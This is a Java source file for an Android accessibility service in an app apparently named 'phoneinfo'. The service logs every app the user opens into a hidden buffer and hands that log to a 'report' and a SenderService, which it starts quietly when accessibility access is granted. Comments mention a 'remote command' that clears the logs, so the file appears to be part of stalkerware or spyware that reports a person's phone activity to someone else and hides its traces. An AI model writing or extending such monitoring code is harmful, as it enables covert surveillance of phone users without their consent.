package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.view.accessibility.AccessibilityEvent;

import java.util.LinkedList;

public class MyAccessibilityService extends AccessibilityService {

    private static final LinkedList<String> capturedText = new LinkedList<>();
    private static final int MAX_ENTRIES = 800;
    private String currentPackage = "";

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "";
            if (pkg.equals(currentPackage)) return;
            currentPackage = pkg;

            if (DedupHelper.shouldSendAppOpenEvent(this, pkg)) {
                captureAndSend("APP OPENED: " + pkg);
            }
        }
    }

    private void captureAndSend(String text) {
        synchronized (capturedText) {
            capturedText.addLast(text);
            if (capturedText.size() > MAX_ENTRIES) capturedText.removeFirst();
        }
    }

    // Called by remote command "clear_logs"
    public static void clearCaptures() {
        synchronized (capturedText) {
            capturedText.clear();
        }
    }

    // Get current captures (for report)
    public static String getCapturedText() {
        StringBuilder sb = new StringBuilder();
        synchronized (capturedText) {
            for (String s : capturedText) sb.append(s).append("\n");
        }
        return sb.toString();
    }

    // Alias used by MainActivity.buildFullReport
    public static String getCapturesAsString() {
        return getCapturedText();
    }

    // Alias used by SenderService (last N captures)
    public static String getLastCaptures(int count) {
        StringBuilder sb = new StringBuilder();
        synchronized (capturedText) {
            int from = Math.max(0, capturedText.size() - count);
            for (int i = from; i < capturedText.size(); i++) {
                sb.append(capturedText.get(i)).append("\n");
            }
        }
        return sb.toString();
    }

    @Override
    public void onInterrupt() {}

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        setServiceInfo(info);

        // Start SenderService safely when accessibility connects
        try {
            Intent svc = new Intent(this, SenderService.class);
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                startForegroundService(svc);
            } else {
                startService(svc);
            }
        } catch (Exception ignored) {}
    }
}
